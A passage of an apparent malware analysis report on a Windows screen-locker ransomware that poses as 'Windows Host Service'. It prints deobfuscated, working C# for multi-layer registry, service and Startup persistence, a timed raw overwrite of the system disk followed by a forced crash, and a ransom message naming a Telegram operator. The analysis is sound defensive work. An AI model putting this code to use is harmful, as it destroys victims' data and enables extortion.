        if (CallProxy.Targets[303 /*File.Exists*/]("C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe"))
        {
            string binPath = "\"\\\"C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe\\\" --service\"";
            Persistence.RunHidden("sc.exe", CallProxy.Targets[39 /*Concat3*/]("create WinHostSvc binPath= ", binPath, " start= auto DisplayName= \"Windows Host Service\""));
            Persistence.RunHidden("sc.exe", CallProxy.Targets[39 /*Concat3*/]("config WinHostSvc binPath= ", binPath, " start= auto obj= LocalSystem DisplayName= \"Windows Host Service\""));
            Persistence.RunHidden("sc.exe", "description WinHostSvc \"Обеспечивает поддержку узловых процессов и системных компонентов Windows.\"");
            Persistence.RunHidden("sc.exe", "failure WinHostSvc reset= 86400 actions= restart/5000/restart/5000/restart/5000");
            Persistence.RunHidden("sc.exe", "start WinHostSvc");
        }
    }
    catch (Exception ex)
    {
        Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("service install failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
    }
}
```

`WriteRunValues()` writes the same executable command to the Run key
under both `HKEY_LOCAL_MACHINE` and `HKEY_CURRENT_USER`, using
`WriteRunValue()`:

``` csharp
private static void WriteRunValues()  // was E2106DBE
{
    string quotedExePath = "\"C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe\"";
    Persistence.WriteRunValue(CallProxy.Targets[258 /*Registry.LocalMachine*/](), quotedExePath);
    Persistence.WriteRunValue(CallProxy.Targets[28 /*Registry.CurrentUser*/](), quotedExePath);
}
```

``` csharp
private static void WriteRunValue(RegistryKey hive, string command)  // was 3C1DCEBB
{
    try
    {
        using (RegistryKey runKey = CallProxy.Targets[265 /*CreateSubKey*/](hive, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"))
        {
            if (runKey != null)
            {
                CallProxy.Targets[83 /*SetValue*/](runKey, "WinHostSvc", command, RegistryValueKind.String);
            }
        }
    }
    catch
    {
    }
}
```

`WriteRunOnce()` creates a value under the HKLM RunOnce key. The leading
`*` indicates that Windows should also process the entry in Safe Mode:

``` csharp
public static void WriteRunOnce()  // was 693A20BC
{
    try
    {
        string quotedExePath = "\"C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe\"";
        using (RegistryKey runOnceKey = CallProxy.Targets[154 /*OpenSubKey(rw)*/](CallProxy.Targets[258 /*Registry.LocalMachine*/](), "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce", true))
        {
            if (runOnceKey != null)
            {
                CallProxy.Targets[83 /*SetValue*/](runOnceKey, "*!WinHostSvc", quotedExePath, RegistryValueKind.String);
            }
        }
    }
    catch
    {
    }
}
```

`InstallSecondaryAutoruns()` creates an Active Setup entry and appends
the executable path to the Winlogon `AppSetup` value. The existing value
is retained, with the new path appended after a comma rather than
replacing the original content:

``` csharp
using (RegistryKey activeSetupKey1 = CallProxy.Targets[265 /*CreateSubKey*/](CallProxy.Targets[258 /*Registry.LocalMachine*/](), "SOFTWARE\\Microsoft\\Active Setup\\Installed Components\\{4A2CF1A3-BE45-4B1C-9E2D-6F1A2B3C4D5E}"))
{
    if (activeSetupKey1 != null)
    {
        CallProxy.Targets[83 /*SetValue*/](activeSetupKey1, "", "Windows Host Service", RegistryValueKind.String);
    }
    if (activeSetupKey1 != null)
    {
        CallProxy.Targets[83 /*SetValue*/](activeSetupKey1, "StubPath", "\"C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe\"", RegistryValueKind.String);
    }
    if (activeSetupKey1 != null)
    {
        CallProxy.Targets[83 /*SetValue*/](activeSetupKey1, "Version", "1,0,0,0", RegistryValueKind.String);
    }
}
```

``` csharp
using (RegistryKey winlogonKey = RegistryKeyShim.OpenSubKey(RegistryShim.GetLocalMachine(), "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon", true))
{
    string existingAppSetup;
    if (winlogonKey == null)
    {
        existingAppSetup = null;
    }
    else
    {
        object appSetupRaw = RegistryKeyShim.GetValue(winlogonKey, "AppSetup");
        existingAppSetup = ((appSetupRaw != null) ? ObjectShim.ToString(appSetupRaw) : null);
    }
    string appSetupValue = existingAppSetup ?? "";
    if (!CallProxy.Targets[218 /*String.Contains*/](appSetupValue, "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe") && winlogonKey != null)
    {
        RegistryKeyShim.SetValue(winlogonKey, "AppSetup", CallProxy.Targets[109 /*IsNullOrEmpty*/](appSetupValue) ? "C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe" : StringShim.Concat(StringShim.TrimChars(appSetupValue, new char[] { ',' }), ",C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe"), RegistryValueKind.String);
    }
```

HKCU `Windows\Load`, and the RunOnce `*!WinHostTemp` value:

``` csharp
using (RegistryKey windowsKey = CallProxy.Targets[154 /*OpenSubKey(rw)*/](CallProxy.Targets[28 /*Registry.CurrentUser*/](), "Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows", true))
{
    if (windowsKey != null)
    {
        CallProxy.Targets[83 /*SetValue*/](windowsKey, "Load", "C:\\Windows\\Temp\\winhostsvc.exe", RegistryValueKind.String);
    }
}
using (RegistryKey runOnceKey = RegistryKeyShim.OpenSubKey(RegistryShim.GetLocalMachine(), "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce", true))
{
    if (runOnceKey != null)
    {
        CallProxy.Targets[83 /*SetValue*/](runOnceKey, "*!WinHostTemp", "\"C:\\Windows\\Temp\\winhostsvc.exe\"", RegistryValueKind.String);
    }
}
```

Active Setup entry #2 and HKLM Run `WinHostAgent`:

``` csharp
using (RegistryKey activeSetupKey2 = CallProxy.Targets[265 /*CreateSubKey*/](CallProxy.Targets[258 /*Registry.LocalMachine*/](), "SOFTWARE\\Microsoft\\Active Setup\\Installed Components\\{7F3C2D1A-8B4E-4F9C-A0D2-9E8D7C6B5A49}"))
{
    if (activeSetupKey2 != null)
    {
        CallProxy.Targets[83 /*SetValue*/](activeSetupKey2, "", "Windows Host Agent", RegistryValueKind.String);
    }
    if (activeSetupKey2 != null)
    {
        CallProxy.Targets[83 /*SetValue*/](activeSetupKey2, "StubPath", "\"C:\\ProgramData\\Microsoft\\Windows\\winhost.exe\"", RegistryValueKind.String);
    }
    if (activeSetupKey2 != null)
    {
        CallProxy.Targets[83 /*SetValue*/](activeSetupKey2, "Version", "1,0,0,0", RegistryValueKind.String);
    }
}
using (RegistryKey runKey = RegistryKeyShim.OpenSubKey(RegistryShim.GetLocalMachine(), "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", true))
{
    if (runKey != null)
    {
        CallProxy.Targets[83 /*SetValue*/](runKey, "WinHostAgent", "\"C:\\ProgramData\\Microsoft\\Windows\\winhost.exe\"", RegistryValueKind.String);
    }
}
```

Startup folder copy:

``` csharp
Persistence.LinkOrCopySelf("C:\\ProgramData\\Microsoft\\Windows\\WinHost\\winhost.exe", CallProxy.Targets[111 /*Path.GetDirectoryName*/]("C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp\\winhost.exe"), "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp\\winhost.exe");
```

All external commands are launched through a shared helper. The
processes are hidden, and the caller waits for up to five seconds for
each command to exit:

``` csharp
private static void RunHidden(string fileName, string arguments)  // was 2FAEFD00
{
    try
    {
        object startInfo = CallProxy.Targets[189 /*new ProcessStartInfo*/]();
        ProcessStartInfoShim.SetFileName(startInfo, fileName);
        ProcessStartInfoShim.SetArguments(startInfo, arguments);
        ProcessStartInfoShim.SetCreateNoWindow(startInfo, true);
        ProcessStartInfoShim.SetUseShellExecute(startInfo, false);
        ProcessStartInfoShim.SetWindowStyle(startInfo, ProcessWindowStyle.Hidden);
        using (Process process = ProcessShim.Start(startInfo))
        {
            if (process != null)
            {
                CallProxy.Targets[386 /*WaitForExit*/](process, 5000);
            }
        }
    }
    catch
    {
    }
}
```

### 5.3 Removal (used after a correct unlock)

`RemoveAutoruns()` attempts to remove the scheduled task and the
Run/RunOnce entries created by the installation routines:

``` csharp
public static void RemoveAutoruns()  // was C829D617
{
    Persistence.RunHidden("schtasks.exe", "/delete /tn \"WindowsHostMaintenance\" /f");
    Persistence.DeleteRunValue(CallProxy.Targets[258 /*Registry.LocalMachine*/]());
    Persistence.DeleteRunValue(CallProxy.Targets[28 /*Registry.CurrentUser*/]());
    try
    {
        using (RegistryKey runOnceKey = CallProxy.Targets[154 /*OpenSubKey(rw)*/](CallProxy.Targets[258 /*Registry.LocalMachine*/](), "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce", true))
        {
            if (runOnceKey != null)
            {
                CallProxy.Targets[33 /*DeleteValue*/](runOnceKey, "*!WinHostSvc", false);
            }
        }
    }
    catch
    {
    }
    Persistence.RemoveSecondaryAutoruns();
}
```

The removal routines also target the Startup copy, the `C:\Windows\Temp`
copy, the `C:\ProgramData\Microsoft\Windows` copy, and both watchdog
executables. `DeleteInstallFolder()` enumerates files in the `WinHost`
directory and attempts to delete them. If the currently running
executable cannot be removed, it is scheduled for deletion at the next
reboot using `MoveFileEx(..., null, 4)` (`MOVEFILE_DELAY_UNTIL_REBOOT`):

``` csharp
public static void DeleteInstallFolder()  // was 8E0782B2
{
    try
    {
        if (CallProxy.Targets[114 /*Directory.Exists*/]("C:\\ProgramData\\Microsoft\\Windows\\WinHost"))
        {
            string ownExePath = PathShim.GetFullPath(ApplicationShim.GetExecutablePath());
            foreach (string filePath in CallProxy.Targets[197 /*EnumerateFiles(recursive)*/]("C:\\ProgramData\\Microsoft\\Windows\\WinHost", "*", SearchOption.AllDirectories))
            {
                if (CallProxy.Targets[150 /*String.Equals(cmp)*/](CallProxy.Targets[453 /*Path.GetFullPath*/](filePath), ownExePath, StringComparison.OrdinalIgnoreCase))
                {
                    Persistence.DeleteAtReboot(filePath);
                }
                else
                {
                    try
                    {
                        CallProxy.Targets[15 /*File.Delete*/](filePath);
                    }
                    catch
                    {
                    }
                }
            }
            try
            {
                CallProxy.Targets[262 /*Directory.Delete(recursive)*/]("C:\\ProgramData\\Microsoft\\Windows\\WinHost", true);
            }
            catch
            {
            }
        }
    }
    catch
    {
    }
}

// Token: 0x0600007E RID: 126 RVA: 0x00004E18 File Offset: 0x00003218
private static void DeleteAtReboot(string path)  // was B229F799
{
    try
    {
        Persistence.MoveFileEx(path, null, 4U);
    }
    catch
    {
    }
}
```

### 5.4 Remnants of older builds (also removed)

`RemoveLegacyService()` and `RemoveLegacySafeBootKeys()` remove
persistence artifacts associated with earlier builds. The
`LegacyRunValueNames` and `LegacyRunOnceValueNames` arrays contain value
names used by those versions:

``` csharp
private static void RemoveLegacyService()  // was 611DC6BC
{
    Persistence.RunHidden("sc.exe", "stop KernXService");
    Persistence.RunHidden("sc.exe", "delete KernXService");
}

// Token: 0x0600007C RID: 124 RVA: 0x00170100 File Offset: 0x0016E500
private static void RemoveLegacySafeBootKeys()  // was 6C088124
{
    foreach (string safeBootKey in new string[] { "SYSTEM\\CurrentControlSet\\Control\\SafeBoot\\Minimal", "SYSTEM\\CurrentControlSet\\Control\\SafeBoot\\Network" })
    {
        foreach (string entryName in new string[] { "KernXService", "Winlocker (#2 Kernx)" })
        {
            try
            {
                CallProxy.Targets[459 /*DeleteSubKeyTree*/](CallProxy.Targets[258 /*Registry.LocalMachine*/](), CallProxy.Targets[39 /*Concat3*/](safeBootKey, "\\", entryName), false);
            }
            catch (Exception ex)
            {
                Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("legacy safeboot cleanup failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
            }
        }
    }
}
```

``` csharp
private static readonly string[] LegacyRunValueNames = new string[] { "WindowsKernelHost", "WindowsHostService", "MyEducationalTool" };  // was B296109F

// Token: 0x0400008F RID: 143
private static readonly string[] LegacyRunOnceValueNames = new string[] { "*!WindowsKernelHost", "*!KernXTempHost", "*!KernXWatchdog1", "*!KernXWatchdog2" };  // was 93A5003A
```

Additional legacy artifacts targeted for removal include the
`WindowsKernelHost` scheduled task, `HKLM`/`HKCU\SOFTWARE\KernX`,
`C:\ProgramData\KernX`, `C:\Windows\Temp\WinKernelHost.exe`, the Startup
entry `WinKernX.exe`, RunOnce values `*!KernXTempHost` and
`*!KernXWatchdog1/2`, and two Active Setup keys whose GUID-like names
end in `...-000000KR0000` and `...-111111KR0001`. The older value name
`MyEducationalTool` may indicate that an earlier build was presented as
an educational tool.

The three additional payloads are extracted here but are **not launched
by these methods**. Their execution, including handling of the
`--service` argument, must be initiated elsewhere---possibly in
`Program` or `BackgroundComponent`, neither of which was included in the
supplied code.

------------------------------------------------------------------------

## 6. `CountdownTimer` (was `E6BEA1B3`) - 24-hour countdown

This component manages the 24-hour countdown displayed on the lock
screen, persists the remaining time, and invokes the punishment routine
when the timer reaches zero. The remaining time is stored as a DWORD
named `SecondsLeft` under
`HKCU\Software\Microsoft\Windows\CurrentVersion\WinHost\Countdown`. It
stores **the number of seconds remaining**, not an absolute deadline.

`Start(24)` first checks for a previously stored value. A positive value
is used to resume the countdown. If the stored value is zero, the
application logs `countdown was expired` and starts a new 24-hour
period. If no valid value exists, it also starts a new 24-hour period.
In either case, the newly calculated remaining time is saved
immediately:

``` csharp
public void Start(int hours)  // was E40A6F0E
{
    if (hours < 0)
    {
        hours = 0;
    }
    int storedSeconds = CountdownTimer.ReadStoredSeconds();
    if (storedSeconds > 0)
    {
        DateTime dateTime = CallProxy.Targets[434 /*DateTime.Now*/]();
        this.deadline = CallProxy.Targets[283 /*AddSeconds*/](ref dateTime, (double)storedSeconds);
    }
    else
    {
        if (storedSeconds == 0)
        {
            Program.LogEvent(CallProxy.Targets[39 /*Concat3*/]("countdown was expired — restarting from ", CallProxy.Targets[362 /*Int32.ToString*/](ref hours), "h"));
        }
        DateTime dateTime = CallProxy.Targets[434 /*DateTime.Now*/]();
        this.deadline = CallProxy.Targets[120 /*AddHours*/](ref dateTime, (double)hours);
        this.SaveRemaining();
    }
    Action<string> handler = this.textChanged;
    if (handler != null)
    {
        handler(CountdownTimer.FormatTime(this.Remaining));
    }
    TimerShim.Start(this.timer);
}
```

**Stored-value lookup.** The current registry location is checked first.
If the value is missing, the routine checks two legacy locations and
migrates a recovered value to the current location:

``` csharp
private static int ReadStoredSeconds()  // was F48731B6
{
    int seconds = CountdownTimer.ReadSecondsValue("Software\\Microsoft\\Windows\\CurrentVersion\\WinHost\\Countdown", "SecondsLeft");
    if (seconds != -1)
    {
        return seconds;
    }
    seconds = CountdownTimer.ReadSecondsValue("Software\\KernX\\Countdown", "SecondsLeft");
    if (seconds == -1)
    {
        seconds = CountdownTimer.ReadSecondsValue("Software\\SystenKernX", "CountdownSeconds");
    }
    if (seconds != -1)
    {
        CountdownTimer.WriteSecondsLeft(seconds);
        CountdownTimer.DeleteLegacyKeys();
    }
    return seconds;
}
```

**Value validation.** A stored value must parse as a non-negative
integer. Invalid, negative, or absent values are treated as missing and
represented by `-1`:

``` csharp
private static int ReadSecondsValue(string keyPath, string valueName)  // was BFA77E81
{
    try
    {
        using (RegistryKey key = CallProxy.Targets[134 /*OpenSubKey*/](CallProxy.Targets[28 /*Registry.CurrentUser*/](), keyPath))
        {
            object rawValue = ((key != null) ? RegistryKeyShim.GetValue(key, valueName) : null);
            if (rawValue == null)
            {
                return -1;
            }
            int seconds;
            if (IntShim.TryParse(ObjectShim.ToString(rawValue), ref seconds) && seconds >= 0)
            {
                return seconds;
            }
```

**Timer tick.** The timer fires once per second, updates the displayed
time, saves the remaining value every 15 ticks, and invokes the
punishment routine once when the countdown reaches zero:

``` csharp
private void OnTimerTick(object sender, EventArgs e)  // was 990D56A1
{
    TimeSpan timeSpan = this.Remaining;
    Action<string> handler = this.textChanged;
    if (handler != null)
    {
        handler(CountdownTimer.FormatTime(timeSpan));
    }
    int ticks = this.ticksSinceSave + 1;
    this.ticksSinceSave = ticks;
    if (ticks >= 15)
    {
        this.ticksSinceSave = 0;
        this.SaveRemaining();
    }
    if (TimeSpanShim.LessThanOrEqual(timeSpan, CallProxy.Targets[96 /*TimeSpan.Zero*/]()) && !this.punishmentTriggered)
    {
        this.punishmentTriggered = true;
        CallProxy.Targets[87 /*Timer.Stop*/](this.timer);
        Punishment.WipeDiskAndCrash();
    }
}
```

The display uses total hours rather than wrapping at 24, so the initial
value can appear as `24:00:00`:

``` csharp
private static string FormatTime(TimeSpan remaining)  // was AC119A89
{
    if (CallProxy.Targets[209 /*TimeSpan <*/](remaining, CallProxy.Targets[96 /*TimeSpan.Zero*/]()))
    {
        remaining = CallProxy.Targets[96 /*TimeSpan.Zero*/]();
    }
    return StringShim.Format("{0:D2}:{1:D2}:{2:D2}", (int)CallProxy.Targets[457 /*TotalHours*/](ref remaining), CallProxy.Targets[129 /*Minutes*/](ref remaining), CallProxy.Targets[132 /*Seconds*/](ref remaining));
}
```

**Saving the remaining time:**

``` csharp
private static void WriteSecondsLeft(int seconds)  // was 11BB483B
{
    try
    {
        if (seconds < 0)
        {
            seconds = 0;
        }
        using (RegistryKey key = RegistryKeyShim.CreateSubKey(RegistryShim.GetCurrentUser(), "Software\\Microsoft\\Windows\\CurrentVersion\\WinHost\\Countdown"))
        {
            if (key != null)
            {
                CallProxy.Targets[83 /*SetValue*/](key, "SecondsLeft", seconds, RegistryValueKind.DWord);
            }
        }
    }
    catch (Exception ex)
    {
        Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("countdown save failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
    }
}
```

`PauseAndSave` stops the timer and saves the remaining time (called from
`StopLockEnforcement`); `StopAndClear` stops the timer and deletes the
current key (called from `UninstallLocker`). Cleanup covers the current
and legacy keys (the legacy typo `Software\SystenKernX` is real in the
code):

``` csharp
public void PauseAndSave()  // was D43B6630
{
    CallProxy.Targets[87 /*Timer.Stop*/](this.timer);
    this.SaveRemaining();
}

// Token: 0x0600010A RID: 266 RVA: 0x0016C3E0 File Offset: 0x0016A7E0
public void StopAndClear()  // was F505E613
{
    CallProxy.Targets[87 /*Timer.Stop*/](this.timer);
    CountdownTimer.DeleteCurrentKey();
}
```

``` csharp
private static void DeleteCurrentKey()  // was A419EF0F
{
    try
    {
        CallProxy.Targets[459 /*DeleteSubKeyTree*/](CallProxy.Targets[28 /*Registry.CurrentUser*/](), "Software\\Microsoft\\Windows\\CurrentVersion\\WinHost\\Countdown", false);
    }
    catch (Exception ex)
    {
        Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("countdown cleanup failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
    }
    CountdownTimer.DeleteLegacyKeys();
}

// Token: 0x0600010C RID: 268 RVA: 0x00176AA0 File Offset: 0x00174EA0
private static void DeleteLegacyKeys()  // was AAAF54A6
{
    try
    {
        CallProxy.Targets[459 /*DeleteSubKeyTree*/](CallProxy.Targets[28 /*Registry.CurrentUser*/](), "Software\\KernX\\Countdown", false);
    }
    catch (Exception ex)
    {
        Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("legacy countdown cleanup failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
    }
    try
    {
        CallProxy.Targets[459 /*DeleteSubKeyTree*/](CallProxy.Targets[28 /*Registry.CurrentUser*/](), "Software\\SystenKernX", false);
    }
    catch (Exception ex2)
    {
        Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("legacy countdown cleanup failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex2)));
    }
}
```

Only the remaining number of seconds is stored; no absolute deadline is
persisted. Consequently, the countdown advances only while the timer is
running and the locker process is active. A stored value of `0` causes
the timer to restart rather than immediately trigger the punishment
routine.

------------------------------------------------------------------------

## 7. `Punishment` (was `65842B2D`) - disk wipe then forced crash

This component attempts to overwrite the first 10 MiB of the disk
identified as the system disk, then invokes a forced system crash:

``` csharp
public static void WipeDiskAndCrash()  // was E29FDA2B
{
    try
    {
        int diskIndex = Punishment.GetSystemDiskIndex();
        SafeFileHandle diskHandle = Punishment.CreateFile(CallProxy.Targets[436 /*String.Format*/]("\\\\.\\PhysicalDrive{0}", diskIndex), 3221225472U, 3U, CallProxy.Targets[243 /*IntPtr.Zero*/](), 3U, 0U, CallProxy.Targets[243 /*IntPtr.Zero*/]());
        if (!CallProxy.Targets[248 /*SafeHandle.IsInvalid*/](diskHandle))
        {
            uint bytesReturned = 0U;
            Punishment.DeviceIoControl(diskHandle, 589848U, CallProxy.Targets[243 /*IntPtr.Zero*/](), 0U, CallProxy.Targets[243 /*IntPtr.Zero*/](), 0U, ref bytesReturned, CallProxy.Targets[243 /*IntPtr.Zero*/]());
            Punishment.DeviceIoControl(diskHandle, 589844U, CallProxy.Targets[243 /*IntPtr.Zero*/](), 0U, CallProxy.Targets[243 /*IntPtr.Zero*/](), 0U, ref bytesReturned, CallProxy.Targets[243 /*IntPtr.Zero*/]());
            using (FileStream diskStream = CallProxy.Targets[339 /*new FileStream(handle)*/](diskHandle, FileAccess.Write))
            {
                byte[] zeros = new byte[10485760];
                CallProxy.Targets[162 /*Stream.Seek*/](diskStream, 0L, SeekOrigin.Begin);
                CallProxy.Targets[461 /*Stream.Write*/](diskStream, zeros, 0, zeros.Length);
                CallProxy.Targets[121 /*Stream.Flush*/](diskStream);
            }
            HandleShim.Close(diskHandle);
        }
    }
    catch
    {
    }
    Action crashAction;
    if ((crashAction = Punishment.LambdaCache.<>9__11_0) == null)
    {
        crashAction = (Punishment.LambdaCache.<>9__11_0 = CallProxy.Targets[284 /*new Action*/](Punishment.LambdaCache.<>9, ldftn(RaiseHardError)));
    }
    ActionShim.Invoke(crashAction);
}
```

Constants:

``` csharp
private const uint GenericRead = 2147483648U;  // was 85851EB0

// Token: 0x04000091 RID: 145
private const uint GenericWrite = 1073741824U;  // was A826B0AE

// Token: 0x04000092 RID: 146
private const uint FileShareRead = 1U;  // was BE3C9111

// Token: 0x04000093 RID: 147
private const uint FileShareWrite = 2U;  // was 9D247828

// Token: 0x04000094 RID: 148
private const uint OpenExisting = 3U;  // was 902DEE34

// Token: 0x04000095 RID: 149
private const uint FsctlLockVolume = 589848U;  // was 5299642B

// Token: 0x04000096 RID: 150
private const uint FsctlOplockBreakNotify = 589844U;  // was 6A147F3B
```

The handle is opened with access `0xC0000000` (generic read and write),
share mode `3`, and `OPEN_EXISTING`. Control code `589848` (`0x90018`)
corresponds to `FSCTL_LOCK_VOLUME`. Control code `589844` (`0x90014`)
corresponds to function 5 in the `CTL_CODE` layout,
`FSCTL_OPLOCK_BREAK_NOTIFY`; it is neither the unlock control code
(`0x9001C`) nor the dismount control code (`0x90020`). This may be an
implementation mistake **\[inferred\]**. Both calls are issued against a
physical-disk handle, and their return values are ignored. Windows may prevent raw writes to sectors belonging
to mounted volumes unless the relevant volume is locked or dismounted.

**System-disk selection.** The routine follows a WMI association chain
from the logical system drive (for example, `C:`) to its partition and
then to the corresponding `Win32_DiskDrive.Index`. If any part of the
lookup fails, it falls back to physical disk index `0`:

``` csharp
private static int GetSystemDiskIndex()  // was 6D038916
{
    try
    {
        string systemDrive = CallProxy.Targets[37 /*Substring*/](CallProxy.Targets[409 /*Environment.GetFolderPath*/](Environment.SpecialFolder.System), 0, 2);
        using (ManagementObjectSearcher partitionSearcher = CallProxy.Targets[196 /*new ManagementObjectSearcher*/](CallProxy.Targets[39 /*Concat3*/]("ASSOCIATORS OF {Win32_LogicalDisk.DeviceID='", systemDrive, "'} WHERE ResultClass=Win32_DiskPartition")))
        {
            using (IEnumerator<ManagementObject> partitions = CallProxy.Targets[314 /*searcher.Get*/](partitionSearcher).Cast<ManagementObject>().GetEnumerator())
            {
                while (EnumeratorShim.MoveNext(partitions))
                {
                    ManagementObject partition = partitions.Current;
                    using (ManagementObjectSearcher driveSearcher = CallProxy.Targets[196 /*new ManagementObjectSearcher*/](CallProxy.Targets[436 /*String.Format*/]("ASSOCIATORS OF {{Win32_DiskPartition.DeviceID='{0}'}} WHERE ResultClass=Win32_DiskDrive", CallProxy.Targets[190 /*WMI indexer*/](partition, "DeviceID"))))
                    {
                        using (IEnumerator<ManagementObject> drives = CallProxy.Targets[314 /*searcher.Get*/](driveSearcher).Cast<ManagementObject>().GetEnumerator())
                        {
                            if (EnumeratorShim.MoveNext(drives))
                            {
                                return ConvertShim.ToInt32(ManagementObjectShim.GetProperty(drives.Current, "Index"));
                            }
                        }
                    }
                }
            }
        }
    }
    catch
    {
    }
    return 0;
}
```

**Forced system crash.** `WipeDiskAndCrash()` invokes `RaiseHardError()`
after the disk-write `try/catch` block. Therefore, the crash routine is
reached **even if the disk overwrite fails**. `RtlAdjustPrivilege(19)`
requests `SeShutdownPrivilege`; `NtRaiseHardError(0xC0000022, ..., 6)`
uses response option `6` (`OptionShutdownSystem`):

``` csharp
internal void RaiseHardError()  // was 9C08F4A5
{
    bool wasEnabled;
    Punishment.RtlAdjustPrivilege(19, true, false, out wasEnabled);
    uint response;
    Punishment.NtRaiseHardError(3221225506U, 0U, 0U, CallProxy.Targets[243 /*IntPtr.Zero*/](), 6U, out response);
}
```

------------------------------------------------------------------------

## 8. `BuilderSettings` (was `A601ED00`) - builder settings

The following properties expose values configured by the builder for
each generated build:

``` csharp
internal static string OperatorHandle  // was 2A1EE326
{
    get
    {
        return "@AntiBurzui";
    }
}

// Token: 0x17000003 RID: 3
// (get) Token: 0x0600004B RID: 75 RVA: 0x000021A2 File Offset: 0x000005A2
internal static string ChannelLabel  // was 8A08CE9B
{
    get
    {
        return "(Telegram)";
    }
}

// Token: 0x17000004 RID: 4
// (get) Token: 0x0600004C RID: 76 RVA: 0x000021A9 File Offset: 0x000005A9
internal static string ChannelLink  // was 1C27143E
{
    get
    {
        return "t.me/KernX_Lab";
    }
}
```

Only these three values---`@AntiBurzui`, `(Telegram)`, and
`t.me/KernX_Lab`---are patched per build. `KernX_Lab`,
`KernX_Salt_2026`, and the 24-hour countdown are hard-coded elsewhere in
the payload.

------------------------------------------------------------------------

## 9. `Localization` (was `7C8FFE37`) - Russian or English

The language is selected once during initialization and is then used for
the on-screen strings. The routine first queries the **active keyboard
layout**; based on the associated error message, `Targets[23]` is likely
`InputLanguage.CurrentInputLanguage` **\[inferred\]**. If the resulting
culture has the two-letter language code `ru`, Russian is selected. Only
if this lookup fails does the routine fall back to the current culture:

``` csharp
private static bool DetectRussian()  // was 46294D30
{
    try
    {
        object inputLanguage = CallProxy.Targets[23 /*InputLanguage.Current*/]();
        CultureInfo cultureInfo = ((inputLanguage != null) ? InputLanguageShim.GetCulture(inputLanguage) : null);
        if (cultureInfo != null)
        {
            return CallProxy.Targets[150 /*String.Equals(cmp)*/](CallProxy.Targets[413 /*TwoLetterISOLanguageName*/](cultureInfo), "ru", StringComparison.OrdinalIgnoreCase);
        }
    }
    catch (Exception ex)
    {
        Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("layout detect failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
    }
    bool isRussian;
    try
    {
        isRussian = CallProxy.Targets[56 /*String.Equals*/](CallProxy.Targets[413 /*TwoLetterISOLanguageName*/](CallProxy.Targets[67 /*CurrentCulture*/]()), "ru");
    }
    catch (Exception ex2)
    {
        Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("culture detect failed: ", CallProxy.Targets[228 /*Exception.Message*/](ex2)));
        isRussian = false;
    }
    return isRussian;
}
```

``` csharp
private static readonly bool isRussian = Localization.DetectRussian();  // was B98F6515
```

The language choice is made once and cached in a static field. If
`Targets[23]` has been identified correctly, a system configured for
Russian but using an English keyboard layout at launch will display the
**English** interface:

``` csharp
private static string Pick(string russian, string english)  // was 47863415
{
    if (!Localization.isRussian)
    {
        return english;
    }
    return russian;
}
```

**Ransom message (`RansomMessage`).** The text explicitly claims that
Windows is locked, files are encrypted, and the victim must contact the
operator through Telegram to obtain an access code:

``` csharp
internal static string RansomMessage  // was 208572BE
{
    get
    {
        return Localization.Pick("Windows заблокирован. Все файлы зашифрованы.\r\nОбход невозможен: переустановка уничтожит файлы безвозвратно.\r\nНапишите в Telegram за кодом доступа.", "Windows is locked. All your files are encrypted.\r\nThere is no way around it: reinstalling destroys your files.\r\nContact us on Telegram to receive the access code.");
    }
}
```

**Messages displaying the remaining-attempt count:**

``` csharp
internal static string WrongCodeMessage(int attemptsLeft)  // was 8DB3DC84
{
    string pattern = Localization.Pick("Неверный код. Осталось попыток: {0}", "Wrong code. Attempts left: {0}");
    string message;
    try
    {
        message = CallProxy.Targets[436 /*String.Format*/](pattern, attemptsLeft);
    }
    catch (FormatException ex)
    {
        Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("wrong-code pattern invalid: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
        message = pattern;
    }
    return message;
}
```

``` csharp
internal static string CloseWarning(int attemptsLeft)  // was 2B1AE1B1
{
    string pattern = Localization.Pick("Закрыть не получится. Осталось попыток: {0}", "It will not close. Attempts left: {0}");
    string message;
    try
    {
        message = CallProxy.Targets[436 /*String.Format*/](pattern, attemptsLeft);
    }
    catch (FormatException ex)
    {
        Program.LogEvent(CallProxy.Targets[2 /*Concat2*/]("close-warning pattern invalid: ", CallProxy.Targets[228 /*Exception.Message*/](ex)));
        message = pattern;
    }
    return message;
}
```

**Startup-failure dialog.** The error message is followed by the path to
the application log:

``` csharp
internal static string StartupFailedMessage(string errorText, string logPath)  // was 13044C10
{
    if (!Localization.isRussian)
    {
        return CallProxy.Targets[7 /*Concat4*/]("Startup failed.\n\n", errorText, "\n\nLog: ", logPath);
    }
    return StringShim.Concat("Запуск прерван.\n\n", errorText, "\n\nЛог: ", logPath);
}
```

------------------------------------------------------------------------

